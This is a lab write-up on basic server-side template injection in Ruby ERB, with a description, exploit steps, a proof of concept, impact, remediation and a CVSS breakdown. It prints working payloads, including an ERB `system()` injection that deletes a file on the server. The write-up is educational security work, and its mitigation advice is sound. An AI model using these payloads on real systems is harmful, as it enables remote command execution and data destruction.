# Title: Basic Server-Side Template Injection

# **Description**

The application passes a URL parameter (`message`) directly into a Ruby ERB (Embedded Ruby) template that is rendered server-side. Instead of treating the parameter as a plain string to be displayed, the template engine **evaluates** it as template code before rendering the output.

ERB uses `<%= ... %>` as the execution tag for expressions whose output is written to the page. When an attacker injects ERB syntax, the server evaluates the embedded code in the context of the Ruby runtime — giving access to the `system()` method for OS command execution.

The vulnerability exists because user input reaches the template **before** rendering, not as a data value passed to a pre-compiled template:

```ruby
# Vulnerable pattern:
ERB.new("Hello, #{user_message}").result   ← user_message is part of the template source

# Safe pattern:
ERB.new("Hello, <%= name %>").result(binding)  ← name is a variable, not template code
```

# **Steps to Exploit**

1. Observe that the application reflects the `?message=` URL parameter directly on the page.
2. Test for SSTI by injecting a math expression: `/?message=<%= 7*7 %>`. If the page renders `49` (not the literal string `<%= 7*7 %>`), the template engine is evaluating the input.
3. Confirm the template engine is Ruby ERB based on the syntax response.
4. Inject the OS command payload to delete the target file:
   ```
   /?message=<%= system("rm /home/carlos/morale.txt") %>
   ```
5. The server evaluates `system("rm /home/carlos/morale.txt")` and deletes the file, completing the lab objective.

# **Proof of Concept**

**Detection payload:**

```
GET /?message=<%= 7*7 %> HTTP/2
```

**Response (confirms evaluation):**

```
Hello, 49
```

**Exploitation payload:**

```
GET /?message=<%= system("rm /home/carlos/morale.txt") %> HTTP/2
```

**Template execution on server:**

```ruby
ERB.new("#{params[:message]}").result
# Evaluates: system("rm /home/carlos/morale.txt")
# OS deletes: /home/carlos/morale.txt
# Returns: true (success)
```

**Screenshot – Lab solved banner confirming the ERB `system()` payload executed and deleted the target file:**

![Lab solved after ERB system() execution](<images/Basic server-side template injection.png>)

# **Impact**

- Arbitrary OS command execution via the web server's template engine.
- Full read/write access to the server's filesystem in the application process context.
- Ability to exfiltrate source code, environment variables, database credentials, and private keys.
- Reverse shell establishment for persistent access.
- In shared-hosting environments, lateral movement to other tenants' data.

# **Mitigation / Remediation**

1. Never pass user-controlled data as template **source code**. User input must only ever be a **variable value** passed to a pre-compiled template.
2. Use sandboxed template engines that restrict available methods (e.g., Liquid, Mustache) instead of full-power engines like ERB, Jinja2, or Twig when rendering user-supplied content.
3. Validate and sanitize the `message` parameter against an allowlist of safe characters before any reflection.
4. Apply the principle of least privilege: the web server process should not have permission to delete files in `/home/carlos/` or any user home directory.
5. Enable Content Security Policy and output encoding as secondary controls — they do not prevent SSTI but limit the impact of reflected output.

# **CVSS Score**

CVSS v3.1 Score: **10.0 (Critical)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H`

# **CVSS Justification**

| Metric | Value | Reasoning |
|---|---|---|
| Attack Vector | Network | Exploitable remotely via a URL parameter in a GET request |
| Attack Complexity | Low | Single payload; no timing, chaining, or authentication required |
| Privileges Required | None | The vulnerable page is publicly accessible |
| User Interaction | None | Entirely attacker-driven |
| Scope | Changed | Template execution crosses from the application into the OS layer |
| Confidentiality | High | Full filesystem and environment access |
| Integrity | High | Arbitrary file deletion and modification demonstrated |
| Availability | High | Attacker can terminate processes or destroy data |
